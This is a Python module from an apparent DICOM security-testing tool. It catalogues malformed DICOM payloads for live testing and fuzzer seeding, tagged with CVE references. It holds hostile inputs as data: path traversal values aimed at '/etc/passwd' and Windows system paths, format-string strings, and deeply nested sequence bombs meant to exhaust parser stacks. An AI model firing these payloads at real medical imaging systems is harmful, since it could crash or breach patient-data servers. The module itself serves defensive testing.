# SPDX-License-Identifier: GPL-2.0-only
"""
C-SCARE Attack Catalog - static DICOM security test payloads

This module is a STATIC CATALOG of hand-built malformed DICOM payloads. It
is not a fuzzing engine: there is no mutation loop and no coverage feedback.
The catalog has two roles in C-SCARE:
  * Black-box DAST  - deliver payloads live at a target and watch for
                      anomalies (see c_scare.deliver / runner).
  * Grey-box seeds  - write payloads to disk as the initial corpus for
                      AFL++ / AFLNet, which own the actual mutation loop.

Pre-built attack patterns derived from:
1. DICOM protocol specification edge cases
2. Real-world CVEs (2019-2026)
3. Fuzzer test cases

Attack Categories:
    ParserAttacks      - Target DICOM file/dataset parsers
    ProtocolAttacks    - Target network stack (PDUs, associations)
    MemoryAttacks      - Buffer overflows, allocation exhaustion
    LogicAttacks       - Semantic confusion, state violations
    StorageSCPAbuseAttacks - Unauthenticated C-STORE import/storage abuse
    CommandInjectionAttacks - Shell injection via storescp exec placeholders
    PathTraversalAttacks - Directory traversal in stored DICOM filenames
    StateMachineAttacks - DICOM state machine (Sta1-Sta13) violations
    CVEAttacks         - CVE-specific reproductions

CVE coverage is tagged at two fidelity levels in each payload's metadata:

  metadata['cve']         - a targeted reproduction / probe of a specific CVE.
  metadata['cve_related'] - a generic bug-class payload *inspired by* a CVE but
                            not claiming to reproduce it (e.g. a static buffer
                            cannot reproduce a heap use-after-free); these also
                            carry metadata['bug_class'].

Targeted (metadata['cve']):
    CVE-2019-11687  - Executable embedding (PEDICOM/ELFDICOM/Mach-O/TIFF
                      polyglots) across all five Part-10 safe zones; see
                      c_scare.polyglot for the PE synthesis, zone enumeration
                      and dual-pipeline validation behind these payloads
    CVE-2022-2119   - SCP path traversal in stored DICOM filenames
    CVE-2022-2120   - SCU path traversal (same payload, RawSCP delivery)
    CVE-2023-32135  - Use-After-Free trigger in DCM parsing (structural seed)
    CVE-2024-24793  - Use-After-Free trigger in File Meta Info (structural seed)
    CVE-2024-24794  - Use-After-Free trigger in Sequence parsing (structural seed)
    CVE-2024-33606  - SSRF via URI Value Representation
    CVE-2024-34509  - dcmdata segfault via invalid DIMSE message (black-box analogue)
    CVE-2026-5663   - OS command injection via storescp exec placeholders
    CVE-2026-50003  - C-GET bit-preserving storage path traversal
    CVE-2026-50254  - storescp association-request memory leak
    CVE-2026-35505  - association-request memory leak in single-process SCPs
    CVE-2026-52868  - worklist per-AE storage path traversal
    CVE-2026-44628  - worklist crafted-query type confusion crash
    CVE-2015-8979   - DCMTK dcmnet/DUL string-handling overflow on the wire
                      (lineage: CVE-2019-1010228, CVE-2021-41689)
    CVE-2022-2121   - DCMTK NULL pointer dereference parsing a malformed file
    CVE-2024-47796  - DCMTK determineMinMax improper array index -> OOB write
    CVE-2025-14607  - DCMTK DcmByteString::makeDicomByteString memory corruption
    CVE-2026-3650   - GDCM memory-leak DoS via non-standard VR in file meta
    CVE-2026-5437   - Orthanc DicomStreamReader meta-header OOB read
                      (sibling CVE-2026-5442; batch CVE-2026-5437..5445)
    CVE-2026-10528  - Orthanc/DCMTK stack overflow via DcmItem::read recursion
                      (structural trigger / regression seed, like the UAF entries)
    CVE-2026-32711  - pydicom FileSet/DICOMDIR path traversal via the
                      Referenced File ID (0004,1500); fixed in pydicom 3.0.2/2.4.5
    CVE-2024-28130  - DCMTK dcmpstat type confusion: VOI LUT Sequence (0028,3010)
                      emitted as a non-SQ VR (Talos TALOS-2024-1957)
    CVE-2015-8396   - GDCM ImageRegionReader::ReadIntoBuffer integer overflow
    CVE-2024-22373  - GDCM JPEG2000Codec::DecodeByStreamsCommon OOB write
    CVE-2024-22391  - GDCM LookupTable::SetLUT heap overflow (palette LUT)
    CVE-2024-25569  - GDCM RAWCodec::DecodeBytes OOB read (geometry vs pixeldata)
    CVE-2025-48429  - GDCM RLECodec::DecodeByStreams OOB read (NumberOfSegments>15)
    CVE-2025-52582  - GDCM Overlay::GrabOverlayFromPixelData OOB read
    CVE-2025-11266  - GDCM encapsulated fragment/BOT integer-underflow OOB write
    CVE-2026-5441   - Orthanc DecodePsmctRle1 (Philips PMSCT_RLE1) OOB read
                      (structural trigger)
    CVE-2026-5442   - Orthanc image-decoder integer overflow (dimensions as UL)
    CVE-2026-5443   - Orthanc PALETTE COLOR width*height 32-bit multiply overflow
    CVE-2026-5444   - Orthanc embedded-PAM image dimension overflow
    CVE-2026-5445   - Orthanc DecodeLookupTable palette index past LUT size
                      (Orthanc 5441..5445 are CERT/CC VU#536588, fixed in 1.12.11)
    CVE-2026-50003  - DCMTK C-GET bit-preserving storage path traversal
                      from a malicious SCP to a client/SCU
    CVE-2026-50254  - DCMTK storescp crafted association request memory leak DoS
    CVE-2026-35505  - DCMTK dcmnet crafted association request memory leak DoS
    CVE-2026-52868  - DCMTK worklist filesystem cross-AE path traversal/read
    CVE-2026-44628  - DCMTK worklist C-FIND type confusion crash

  Config-file CVEs exercised by the grey-box dcmqrscp track live under
  fuzz/configs/malformed/: CVE-2020-36855, CVE-2022-4981.

Inspired-by bug classes (metadata['cve_related'], not reproductions):
    CVE-2024-22100  - heap overflow      -> integer-overflow / oversized-value
    CVE-2024-25578  - out-of-bounds write -> length-mismatch / oob-offset / lut-bounds
    CVE-2024-28877  - stack overflow      -> recursion-stack-exhaustion

Example:
    from c_scare.attacks import ParserAttacks, CVEAttacks, ProtocolSeedGenerator
    
    # Generate test corpus
    corpus = ParserAttacks.generate_corpus('/output', count=100)
    
    # CVE-specific tests
    for attack in CVEAttacks.cve_2024_24793_duplicate_meta_tags():
        test_target(attack.payload)
    
    # Seed an AFL++/AFLNet corpus (the engines own the mutation loop)
    for result in ProtocolSeedGenerator.all(count=100):
        save_seed(result.payload)
"""

from dataclasses import dataclass
from typing import Any, Dict, Generator, List, Optional, Tuple, Union
import base64
import io
import random
import struct
import os
import zipfile
import zlib

from .element import Element, Dataset, Tag, VR
from .corruptor import Corruptor, Override, Injection, InjectionPoint
from .pixel import EncapsulatedPixelData, Fragment
from .file import (
    CARRIER_UID_ROOT,
    DICM_PREFIX,
    EXPLICIT_VR_LE_UID,
    FILE_META_VERSION,
    IMPLEMENTATION_CLASS_UID,
    PART10_PREAMBLE_LEN,
    DicomFile,
    minimal_dataset,
    part10_file,
    secondary_capture_carrier,
    standard_file_meta,
)
from .fileset import FileSetMutation, build_dicomdir_traversal_payload
from .monitor import ProtocolMonitor
from .results import AttackResult, AttackVerdict
from .transport import REGION_DATA_SET, REGION_WHOLE_FILE
from .polyglot import (
    ELF_HEADER_LEN, ELF_PHDR_LEN, ELF_TYPE_DYN, ELF_TYPE_EXEC, FILE_ALIGNMENT,
    align_up, dos_header, dos_stub, elf_fragments, elf_header, elf_image,
    embed_in_carrier, filler, inspect_carrier, macho_header, macho_image,
    pe_fragments, pe_headers_len, pe_image, shannon_entropy,
)

# Scapy imports - may not be available in all environments
try:
    from .scapy_dicom import (
        DICOM, A_ASSOCIATE_RQ, A_ASSOCIATE_AC, A_ASSOCIATE_RJ,
        P_DATA_TF, A_RELEASE_RQ, A_RELEASE_RP, A_ABORT,
        C_ECHO_RQ, C_ECHO_RSP, C_STORE_RQ, C_FIND_RQ, C_MOVE_RQ,
        N_CREATE_RQ, N_SET_RQ, N_ACTION_RQ, N_GET_RQ, N_DELETE_RQ,
        N_EVENT_REPORT_RQ,
        PresentationDataValueItem,
        DICOMVariableItem, DICOMApplicationContext, DICOMUserInformation,
        DICOMPresentationContextRQ, DICOMAbstractSyntax, DICOMTransferSyntax,
        DICOMMaximumLength, DICOMImplementationClassUID,
        build_presentation_context_rq, build_user_information,
        DEFAULT_TRANSFER_SYNTAX_UID, VERIFICATION_SOP_CLASS_UID,
        IMPLICIT_VR_LITTLE_ENDIAN_UID, EXPLICIT_VR_LITTLE_ENDIAN_UID,
        CT_IMAGE_STORAGE_SOP_CLASS_UID, IMPLEMENTATION_CLASS_UID,
        MR_IMAGE_STORAGE_SOP_CLASS_UID, SECONDARY_CAPTURE_SOP_CLASS_UID,
        MODALITY_WORKLIST_FIND_SOP_CLASS_UID,
        MPPS_SOP_CLASS_UID, STORAGE_COMMITMENT_SOP_CLASS_UID,
        STORAGE_COMMITMENT_SOP_INSTANCE_UID,
        raw_ae_title, raw_item, raw_presentation_context,
        raw_user_information, raw_associate_rq_with_items,
        raw_associate_rq, raw_release_rq,
        _uid_to_bytes,
    )
    SCAPY_DICOM_AVAILABLE = True
except Exception:
    SCAPY_DICOM_AVAILABLE = False
    DEFAULT_TRANSFER_SYNTAX_UID = '1.2.840.10008.1.2'
    IMPLICIT_VR_LITTLE_ENDIAN_UID = '1.2.840.10008.1.2'
    EXPLICIT_VR_LITTLE_ENDIAN_UID = '1.2.840.10008.1.2.1'
    VERIFICATION_SOP_CLASS_UID = '1.2.840.10008.1.1'
    CT_IMAGE_STORAGE_SOP_CLASS_UID = '1.2.840.10008.5.1.4.1.1.2'
    MR_IMAGE_STORAGE_SOP_CLASS_UID = '1.2.840.10008.5.1.4.1.1.4'
    SECONDARY_CAPTURE_SOP_CLASS_UID = '1.2.840.10008.5.1.4.1.1.7'
    MODALITY_WORKLIST_FIND_SOP_CLASS_UID = '1.2.840.10008.5.1.4.31'
    IMPLEMENTATION_CLASS_UID = '1.2.3.4.5.6.7.8.9'

try:
    from scapy.compat import raw
    from scapy.packet import fuzz, Packet
    from scapy.volatile import RandByte, RandShort, RandInt, RandString
    SCAPY_PACKET_AVAILABLE = True
except Exception:
    SCAPY_PACKET_AVAILABLE = False
    raw = bytes
    def fuzz(pkt): return pkt

SCAPY_AVAILABLE = SCAPY_DICOM_AVAILABLE and SCAPY_PACKET_AVAILABLE

__all__ = [
    'AttackVerdict',
    'AttackResult',
    # Attack pattern classes
    'ParserAttacks',
    'ProtocolAttacks',
    'NegotiationAttacks',
    'MemoryAttacks',
    'LogicAttacks',
    'StorageSCPAbuseAttacks',
    'CommandInjectionAttacks',
    'PathTraversalAttacks',
    'StateMachineAttacks',
    'DimseNAttacks',
    'FileSetAttack',
    'FileSetAttacks',
    'CVEAttacks',
    'FuzzerRegressionAttacks',
    # Seed generators (corpus emitters for AFL++/AFLNet; not fuzzing engines)
    'ProtocolSeedGenerator',
    'TargetedSeedGenerator',
    'CombinedAttacks',
    # Deprecated aliases
    'ProtocolFuzzer',
    'TargetedFuzzer',
]


# =============================================================================
# File-set Attacks - multi-file PS3.10/PS3.11 media recipes
# =============================================================================

@dataclass(frozen=True)
class FileSetAttack:
    """A recipe materialized by ``c-scare media attacks``.

    File-set attacks are directory trees, not byte strings, so they do not use
    :class:`AttackResult` and are not routed through C-STORE or raw-PDU DAST.
    """

    name: str
    mutation: FileSetMutation
    description: str
    expected_issue: str
    value: Optional[str] = None
    reference: str = 'DICOM PS3.10 Sections 8.1-8.6'


class FileSetAttacks:
    """Named logical-media attacks built from a valid pydicom File-set."""

    _CASES = (
        FileSetAttack(
            'fileset_path_escape_relative',
            FileSetMutation.REFERENCED_FILE_ID,
            'Referenced File ID escapes above the File-set root',
            'fileset.path-escape', r'..\..\..\TARGET'),
        FileSetAttack(
            'fileset_path_escape_posix',
            FileSetMutation.REFERENCED_FILE_ID,
            'Referenced File ID targets a POSIX system path',
            'fileset.path-escape', r'..\..\..\etc\passwd'),
        FileSetAttack(
            'fileset_path_escape_windows',
            FileSetMutation.REFERENCED_FILE_ID,
            'Referenced File ID targets a Windows temporary path',
            'fileset.path-escape',
            r'..\..\..\Windows\Temp\CSCARE'),
        FileSetAttack(
            'fileset_file_id_component_too_long',
            FileSetMutation.FILE_ID_COMPONENT,
            'File ID component exceeds the eight-character limit',
            'fileset.file-id-character', 'TOOLONG09'),
        FileSetAttack(
            'fileset_file_id_invalid_character',
            FileSetMutation.FILE_ID_COMPONENT,
            'File ID component contains a prohibited hyphen',
            'fileset.file-id-character', 'BAD-NAME'),
        FileSetAttack(
            'fileset_file_id_too_deep',
            FileSetMutation.FILE_ID_DEPTH,
            'File ID contains nine components instead of at most eight',
            'fileset.file-id-depth'),
        FileSetAttack(
            'fileset_duplicate_referenced_file_id',
            FileSetMutation.DUPLICATE_FILE_ID,
            'Two IMAGE records reference the same File ID',
            'fileset.duplicate-file-id',
            reference='DICOM PS3.3 Section F.2.1'),
        FileSetAttack(
            'fileset_descriptor_path_escape',
            FileSetMutation.DESCRIPTOR_FILE_ID,
            'File-set Descriptor File ID escapes above the File-set root',
            'fileset.descriptor-path-escape',
            reference='DICOM PS3.3 Table F.3-2'),
        FileSetAttack(
            'fileset_missing_descriptor_file',
            FileSetMutation.MISSING_DESCRIPTOR_FILE,
            'DICOMDIR references an absent File-set Descriptor File',
            'fileset.descriptor-missing-file',
            reference='DICOM PS3.3 Table F.3-2'),
        FileSetAttack(
            'fileset_missing_referenced_file',
            FileSetMutation.MISSING_FILE,
            'DICOMDIR references an instance absent from the File-set',
            'fileset.missing-file'),
        FileSetAttack(
            'fileset_unreferenced_dicom_file',
            FileSetMutation.UNREFERENCED_FILE,
            'File-set contains a DICOM SOP Instance absent from DICOMDIR',
            'fileset.unreferenced-file'),
        FileSetAttack(
            'fileset_corrupt_referenced_file',
            FileSetMutation.CORRUPT_FILE,
            'Referenced member is not a parseable DICOM file',
            'fileset.instance-parse'),
        FileSetAttack(
            'fileset_record_type_confusion',
            FileSetMutation.RECORD_TYPE,
            'IMAGE SOP Instance is mislabeled as an SR DOCUMENT record',
            'fileset.record-type',
            reference='DICOM PS3.3 Sections F.4-F.5'),
        FileSetAttack(
            'fileset_missing_patient_id_key',
            FileSetMutation.DIRECTORY_KEY,
            'PATIENT record has an empty Type 1 Patient ID key',
            'fileset.directory-key', 'PATIENT:PatientID',
            reference='DICOM PS3.3 Table F.5-1'),
        FileSetAttack(
            'fileset_missing_study_instance_uid_key',
            FileSetMutation.DIRECTORY_KEY,
            'STUDY record has an empty Type 1 Study Instance UID key',
            'fileset.directory-key', 'STUDY:StudyInstanceUID',
            reference='DICOM PS3.3 Table F.5-2'),
        FileSetAttack(
            'fileset_missing_series_instance_uid_key',
            FileSetMutation.DIRECTORY_KEY,
            'SERIES record has an empty Type 1 Series Instance UID key',
            'fileset.directory-key', 'SERIES:SeriesInstanceUID',
            reference='DICOM PS3.3 Table F.5-3'),
        FileSetAttack(
            'fileset_missing_instance_number_key',
            FileSetMutation.DIRECTORY_KEY,
            'IMAGE record has an empty Type 1 Instance Number key',
            'fileset.directory-key', 'IMAGE:InstanceNumber',
            reference='DICOM PS3.3 Table F.5-4'),
        FileSetAttack(
            'fileset_duplicate_patient_id',
            FileSetMutation.DUPLICATE_PATIENT_ID,
            'Two PATIENT records use the same Patient ID',
            'fileset.patient-id',
            reference='DICOM PS3.3 Section F.5.1'),
        FileSetAttack(
            'fileset_duplicate_study_instance_uid',
            FileSetMutation.DUPLICATE_STUDY_UID,
            'Two STUDY records use the same Study Instance UID',
            'fileset.study-uid',
            reference='DICOM PS3.3 Section F.5.2'),
        FileSetAttack(
            'fileset_duplicate_series_instance_uid',
            FileSetMutation.DUPLICATE_SERIES_UID,
            'Two SERIES records use the same Series Instance UID',
            'fileset.series-uid',
            reference='DICOM PS3.3 Section F.5.3'),
        FileSetAttack(
            'fileset_sop_class_reference_mismatch',
            FileSetMutation.SOP_CLASS_REFERENCE,
            'Directory record SOP Class differs from the referenced file',
            'fileset.sop-class-mismatch'),
        FileSetAttack(
            'fileset_sop_instance_reference_mismatch',
            FileSetMutation.SOP_INSTANCE_REFERENCE,
            'Directory record SOP Instance differs from the referenced file',
            'fileset.sop-instance-mismatch'),
        FileSetAttack(
            'fileset_transfer_syntax_reference_mismatch',
            FileSetMutation.TRANSFER_SYNTAX_REFERENCE,
            'Directory record Transfer Syntax differs from the referenced file',
            'fileset.transfer-syntax-mismatch'),
        FileSetAttack(
            'fileset_profile_transfer_syntax_violation',
            FileSetMutation.PROFILE_TRANSFER_SYNTAX,
            'File and directory agree on a syntax forbidden by STD-GEN-CD',
            'profile.transfer-syntax',
            reference='DICOM PS3.11 Table D.3-1'),
        FileSetAttack(
            'fileset_member_meta_sop_class_mismatch',
            FileSetMutation.MEMBER_META_SOP_CLASS,
            'Member File Meta SOP Class differs from the member Data Set',
            'fileset.member-sop-class',
            reference='DICOM PS3.10 Table 7.1-1'),
        FileSetAttack(
            'fileset_member_meta_sop_instance_mismatch',
            FileSetMutation.MEMBER_META_SOP_INSTANCE,
            'Member File Meta SOP Instance differs from the member Data Set',
            'fileset.member-sop-instance',
            reference='DICOM PS3.10 Table 7.1-1'),
        FileSetAttack(
            'fileset_missing_image_type_directory_key',
            FileSetMutation.PROFILE_IMAGE_TYPE_KEY,
            'Referenced image has Image Type but its DICOMDIR record does not',
            'profile.image-type-key',
            reference='DICOM PS3.11 Table D.3-2'),
        FileSetAttack(
            'fileset_missing_referenced_image_directory_key',
            FileSetMutation.PROFILE_REFERENCED_IMAGE_KEY,
            'Referenced image has a Referenced Image Sequence but its '
            'DICOMDIR record does not',
            'profile.referenced-image-key',
            reference='DICOM PS3.11 Table D.3-2'),
        FileSetAttack(
            'fileset_forbidden_consistency_flag',
            FileSetMutation.FILE_SET_CONSISTENCY,
            'File-set Consistency Flag uses the retired forbidden FFFF value',
            'fileset.consistency-flag',
            reference='DICOM PS3.3 Table F.3-3'),
        FileSetAttack(
            'fileset_offset_cycle',
            FileSetMutation.OFFSET_CYCLE,
            'Directory record next-offset points back to itself',
            'fileset.offset-cycle'),
        FileSetAttack(
            'fileset_offset_missing_target',
            FileSetMutation.OFFSET_MISSING_TARGET,
            'Directory record points to an offset with no sequence item',
            'fileset.offset-target'),
        FileSetAttack(
            'fileset_invalid_root_first_offset',
            FileSetMutation.ROOT_FIRST_OFFSET,
            'Root Directory Entity first offset has no sequence item',
            'fileset.offset-root',
            reference='DICOM PS3.3 Table F.3-3'),
        FileSetAttack(
            'fileset_invalid_root_last_offset',
            FileSetMutation.ROOT_LAST_OFFSET,
            'Root Directory Entity last offset has no sequence item',
            'fileset.offset-root',
            reference='DICOM PS3.3 Table F.3-3'),
        FileSetAttack(
            'fileset_orphan_record',
            FileSetMutation.ORPHAN_RECORD,
            'A valid directory record is unreachable from the root hierarchy',
            'fileset.orphan-record'),
        FileSetAttack(
            'fileset_inactive_referenced_record',
            FileSetMutation.INACTIVE_RECORD,
            'Referenced IMAGE record is linked but marked not in use',
            'fileset.record-in-use'),
        FileSetAttack(
            'fileset_dicomdir_sop_class_mismatch',
            FileSetMutation.DICOMDIR_SOP_CLASS,
            'DICOMDIR File Meta claims a non-directory SOP Class',
            'fileset.dicomdir-sop-class'),
        FileSetAttack(
            'fileset_invalid_file_set_uid',
            FileSetMutation.DICOMDIR_SOP_INSTANCE,
            'DICOMDIR File Meta contains an invalid File-set UID',
            'fileset.dicomdir-sop-instance',
            reference='DICOM PS3.10 Section 8.6'),
        FileSetAttack(
            'fileset_invalid_dicomdir_meta_version',
            FileSetMutation.DICOMDIR_META_VERSION,
            'DICOMDIR File Meta Information does not indicate version 1',
            'fileset.dicomdir-meta-version',
            reference='DICOM PS3.10 Table 7.1-1'),
        FileSetAttack(
            'fileset_implicit_vr_dicomdir',
            FileSetMutation.DICOMDIR_TRANSFER_SYNTAX,
            'DICOMDIR uses Implicit VR rather than required Explicit VR LE',
            'fileset.dicomdir-transfer-syntax'),
        FileSetAttack(
            'fileset_invalid_file_set_id',
            FileSetMutation.FILE_SET_ID,
            'File-set ID uses characters outside the PS3.10 repertoire',
            'fileset.id'),
        FileSetAttack(
            'fileset_missing_dicomdir',
            FileSetMutation.MISSING_DICOMDIR,
            'File-set has no DICOMDIR member',
            'fileset.dicomdir',
            reference='DICOM PS3.10 Section 8.6'),
        FileSetAttack(
            'fileset_misplaced_dicomdir',
            FileSetMutation.MISPLACED_DICOMDIR,
            'DICOMDIR exists below the File-set root instead of at the root',
            'fileset.dicomdir',
            reference='DICOM PS3.11 Section D.3.3'),
        FileSetAttack(
            'fileset_corrupt_dicomdir',
            FileSetMutation.CORRUPT_DICOMDIR,
            'DICOMDIR is not a parseable DICOM File',
            'fileset.dicomdir-parse',
            reference='DICOM PS3.10 Section 8.6'),
        FileSetAttack(
            'fileset_empty_directory',
            FileSetMutation.EMPTY_DIRECTORY,
            'STD-GEN-CD DICOMDIR contains no directory records',
            'fileset.empty-directory'),
        FileSetAttack(
            'fileset_duplicate_dicomdir',
            FileSetMutation.DUPLICATE_DICOMDIR,
            'File-set contains a second nested DICOMDIR file',
            'fileset.dicomdir-count'),
    )

    @classmethod
    def all(cls) -> Generator[FileSetAttack, None, None]:
        yield from cls._CASES


# =============================================================================
# Parser Attacks - Target DICOM file/dataset parsers
# =============================================================================

class ParserAttacks:
    """
    Attacks targeting DICOM parsers (viewers, PACS, libraries).
    
    These generate malformed DICOM files/datasets that may crash or
    confuse parsers.
    """
    
    @staticmethod
    def invalid_vr(vr: str = 'XX') -> AttackResult:
        """Element with invalid VR code."""
        ds = Dataset() / Element.raw(
            tag=0x00100010,
            vr=vr,
            value=b'Test^Patient'
        )
        return AttackResult(
            name='invalid_vr',
            category='parser',
            payload=ds.encode(),
            description=f'PatientName with invalid VR "{vr}"',
            expected_behavior='Parser should reject or handle gracefully',
            metadata={'vr': vr}
        )
    
    @staticmethod
    def length_overflow(declared: int = 0xFFFFFFFE, actual: int = 10) -> AttackResult:
        """Length field larger than actual data.

        Uses 32-bit string VR UT when ``declared > 0xFFFF`` so Explicit VR
        parsers read the 4-byte length field rather than reading the 2 reserved
        bytes after a 16-bit VR (like PN) as a zero length.
        """
        vr = 'UT' if declared > 0xFFFF else 'PN'
        tag = 0x00104000 if vr == 'UT' else 0x00100010
        ds = Dataset() / Element.raw(
            tag=tag,
            vr=vr,
            length=declared,
            value=b'X' * actual
        )
        return AttackResult(
            name='length_overflow',
            category='parser',
            payload=ds.encode(),
            description=f'Declared length {declared:#x}, actual {actual}',
            expected_behavior='Parser should detect length mismatch',
            metadata={'declared': declared, 'actual': actual,
                      'bug_class': 'length-overflow'}
        )
    
    @staticmethod
    def length_underflow(declared: int = 1, actual: int = 1000) -> AttackResult:
        """Length field smaller than actual data."""
        ds = Dataset() / Element.raw(
            tag=0x00100010,
            vr='PN',
            length=declared,
            value=b'X' * actual
        )
        return AttackResult(
            name='length_underflow',
            category='parser',
            payload=ds.encode(),
            description=f'Declared length {declared}, actual {actual}',
            expected_behavior='Parser may read beyond declared boundary',
            metadata={'declared': declared, 'actual': actual,
                      'bug_class': 'length-mismatch'}
        )
    
    @staticmethod
    def undefined_length_abuse() -> AttackResult:
        """Undefined length without proper delimitation.

        Uses 32-bit VR OB on (7FE0,0010) Pixel Data so Explicit VR parsers read
        the 4-byte 0xFFFFFFFF undefined length (a 16-bit VR like LO has no
        reserved field, so ``LO\\x00\\x00`` would be read as length 0).
        """
        data = struct.pack('<HH', 0x7FE0, 0x0010)  # Pixel Data tag
        data += b'OB'  # 32-bit VR supporting undefined length
        data += b'\x00\x00'  # Reserved
        data += struct.pack('<I', 0xFFFFFFFF)  # Undefined length
        data += b'AAAA' * 100  # Data without item/sequence delimiter
        
        return AttackResult(
            name='undefined_length_abuse',
            category='parser',
            payload=data,
            description='Undefined length without sequence delimiter',
            expected_behavior='Parser should timeout or reject',
            metadata={
                'coverage_scope': 'undefined-length-handling',
                'bug_class': 'unterminated-undefined-length',
                'target_field': '(7FE0,0010) Pixel Data',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )
    
    @staticmethod
    def sequence_bomb(depth: int = 500) -> AttackResult:
        """Deeply nested sequences (stack overflow attempt)."""
        data = b''
        for _ in range(depth):
            data += struct.pack('<HH', 0x0040, 0xA730)  # Content Sequence
            data += b'SQ'
            data += b'\x00\x00'
            data += struct.pack('<I', 0xFFFFFFFF)  # Undefined length
            data += struct.pack('<HH', 0xFFFE, 0xE000)  # Item tag
            data += struct.pack('<I', 0xFFFFFFFF)  # Undefined length
        
        for _ in range(depth):
            data += struct.pack('<HH', 0xFFFE, 0xE00D)  # Item delim
            data += struct.pack('<I', 0)
            data += struct.pack('<HH', 0xFFFE, 0xE0DD)  # Sequence delim
            data += struct.pack('<I', 0)
        
        return AttackResult(
            name='sequence_bomb',
            category='parser',
            payload=data,
            description=f'Sequence nested {depth} levels deep',
            expected_behavior='Parser may stack overflow or hang',
            metadata={'depth': depth, 'bug_class': 'recursion-stack-exhaustion',
                      'cve_related': 'CVE-2024-28877'}
        )
    
    @staticmethod
    def tag_out_of_order() -> AttackResult:
        """Tags not in ascending order."""
        ds = Dataset()
        ds._force_append(Element(0x0020, 0x000D, 'UI', '1.2.3'))  # Study UID
        ds._force_append(Element(0x0010, 0x0010, 'PN', 'Doe^John'))  # Patient Name
        
        return AttackResult(
            name='tag_out_of_order',
            category='parser',
            payload=ds.encode(),
            description='Tags in descending order',
            expected_behavior='Parser should reject or sort',
            metadata={
                'preserve_element_order': True,
                'coverage_scope': 'element-ordering',
                'bug_class': 'descending-tag-order',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )
    
    @staticmethod
    def duplicate_tag() -> AttackResult:
        """Same tag appears twice (duplicate-tag handling; lineage:
        CVE-2024-24793, whose targeted reproduction lives in CVEAttacks)."""
        ds = Dataset()
        ds._force_append(Element(0x0010, 0x0010, 'PN', 'Doe^John'))
        ds._force_append(Element(0x0010, 0x0010, 'PN', 'Evil^Patient'))
        
        return AttackResult(
            name='duplicate_tag',
            category='parser',
            payload=ds.encode(),
            description='PatientName appears twice',
            expected_behavior='Parser behavior undefined - may use either',
            metadata={'bug_class': 'duplicate-tag', 'cve_related': 'CVE-2024-24793'}
        )
    
    @staticmethod
    def null_in_string() -> AttackResult:
        """Null bytes embedded in string value."""
        ds = Dataset() / Element(0x0010, 0x0010, 'PN', 'Doe\x00^John\x00\x00')
        
        return AttackResult(
            name='null_in_string',
            category='parser',
            payload=ds.encode(),
            description='Null bytes in PatientName',
            expected_behavior='Parser may truncate or include nulls',
            metadata={
                'coverage_scope': 'string-value-sanitization',
                'bug_class': 'embedded-null-truncation',
                'target_field': '(0010,0010) Patient Name',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )
    
    @staticmethod
    def format_string_injection() -> AttackResult:
        """Format string patterns in string VR."""
        ds = Dataset()
        ds = ds / Element(0x0008, 0x1030, 'LO', '%s%s%s%s%s%s%s%s%n')  # Study Description
        ds = ds / Element(0x0010, 0x0010, 'PN', '%x%x%x%x%x%x%x%x')  # Patient Name
        
        return AttackResult(
            name='format_string_injection',
            category='parser',
            payload=ds.encode(),
            description='Format string patterns in string tags',
            expected_behavior='Parser should not interpret as format strings',
            metadata={'bug_class': 'format-string'}
        )
    
    @staticmethod
    def path_traversal_in_string() -> AttackResult:
        """Path traversal patterns in string VR."""
        ds = Dataset()
        ds = ds / Element(0x0008, 0x1010, 'SH', '../../../etc/passwd')  # Station Name
        ds = ds / Element(0x0010, 0x0010, 'PN', '..\\..\\..\\Windows\\System32')
        
        return AttackResult(
            name='path_traversal_in_string',
            category='parser',
            payload=ds.encode(),
            description='Path traversal sequences in string tags',
            expected_behavior='Parser should sanitize paths',
            metadata={'bug_class': 'path-traversal', 'cve_related': 'CVE-2022-2119'}
        )
    
    @staticmethod
    def unicode_expansion() -> AttackResult:
        """Non-ASCII text for character conversion testing."""
        dataset = Dataset()
        dataset.add(0x0008, 0x0005, 'CS', 'ISO_IR 192')
        dataset.add(0x0010, 0x0010, 'PN', b'\xc4\x80' * 1000)
        return AttackResult(
            name='unicode_expansion',
            category='parser',
            payload=dataset.encode(),
            description='Unicode that may expand during conversion',
            expected_behavior='Parser should handle encoding safely',
            metadata={'bug_class': 'charset-expansion'}
        )
    
    @staticmethod
    def generate_corpus(output_dir: str, count: int = 100) -> List[AttackResult]:
        """Generate fuzzing corpus of malformed DICOM files."""
        os.makedirs(output_dir, exist_ok=True)
        results = []
        
        attacks = [
            ('invalid_vr_XX', lambda: ParserAttacks.invalid_vr('XX')),
            ('invalid_vr_00', lambda: ParserAttacks.invalid_vr('\x00\x00')),
            ('length_overflow', lambda: ParserAttacks.length_overflow()),
            ('length_underflow', lambda: ParserAttacks.length_underflow()),
            ('undefined_length', ParserAttacks.undefined_length_abuse),
            ('sequence_bomb_10', lambda: ParserAttacks.sequence_bomb(10)),
            ('sequence_bomb_100', lambda: ParserAttacks.sequence_bomb(100)),
            ('tag_out_of_order', ParserAttacks.tag_out_of_order),
            ('duplicate_tag', ParserAttacks.duplicate_tag),
            ('null_in_string', ParserAttacks.null_in_string),
            ('format_string', ParserAttacks.format_string_injection),
            ('path_traversal', ParserAttacks.path_traversal_in_string),
        ]
        
        for name, attack_fn in attacks:
            if len(results) >= count:
                break
            result = attack_fn()
            filepath = os.path.join(output_dir, f'{name}.dcm')

            file_data = part10_file(standard_file_meta(), dataset=result.payload)

            with open(filepath, 'wb') as f:
                f.write(file_data)
            
            result.metadata['filepath'] = filepath
            results.append(result)
        
        return results

    # -------------------------------------------------------------------------
    # Encoding-level confusion: the dataset disagrees with its declared syntax
    # -------------------------------------------------------------------------

    @staticmethod
    def sequence_depth_bomb(depth: int = 512) -> AttackResult:
        """Sequences nested ``depth`` levels deep, all undefined-length.

        Distinct from ``sequence_bomb``, which is wide rather than deep: a
        recursive-descent parser recurses once per level here, so the cost is
        stack rather than heap. Undefined lengths mean the depth is not
        knowable until the parser has already descended.
        """
        item_tag = struct.pack('<HHI', 0xFFFE, 0xE000, 0xFFFFFFFF)
        item_end = struct.pack('<HHI', 0xFFFE, 0xE00D, 0)
        sq_open = struct.pack('<HH2sHI', 0x0040, 0xA730, b'SQ', 0, 0xFFFFFFFF)
